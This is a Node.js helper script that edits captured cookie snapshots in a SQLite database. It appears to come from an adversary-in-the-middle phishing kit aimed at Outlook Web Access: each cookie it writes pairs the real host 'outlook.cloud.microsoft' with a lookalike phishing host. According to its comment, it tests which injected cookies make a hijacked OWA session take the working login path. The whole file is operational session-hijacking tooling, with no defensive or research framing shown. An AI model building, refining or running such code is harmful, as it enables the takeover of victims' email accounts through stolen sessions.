'use strict';
// Add (or override) cookies on the session's latest snapshot, to test what makes
// OWA take the working (OIDC) path. Env: SID, ADD="name=value,name2=value2".
const Database = require('better-sqlite3');
const db = new Database('/data/data/sable.sqlite');
const sid = process.env.SID;
const row = db.prepare('select rowid, cookies_json from snapshots where session_id = ? order by at desc limit 1').get(sid);
if (!row) { console.log('no snapshot'); process.exit(1); }
let cookies = JSON.parse(row.cookies_json);
for (const kv of String(process.env.ADD || '').split(',').filter(Boolean)) {
  const i = kv.indexOf('=');
  const name = kv.slice(0, i); const value = kv.slice(i + 1);
  cookies = cookies.filter((c) => c.name !== name);
  cookies.push({ name, value, domain: '', path: '/', secure: true, httpOnly: false, sameSite: 'None', expires: null, maxAge: null, origHost: 'outlook.cloud.microsoft', phishHost: 'outlook.cloud.cloudcrn.live' });
}
db.prepare('update snapshots set cookies_json = ? where rowid = ?').run(JSON.stringify(cookies), row.rowid);
console.log('now', cookies.length, 'cookies:', cookies.map((c) => c.name).join(', '));
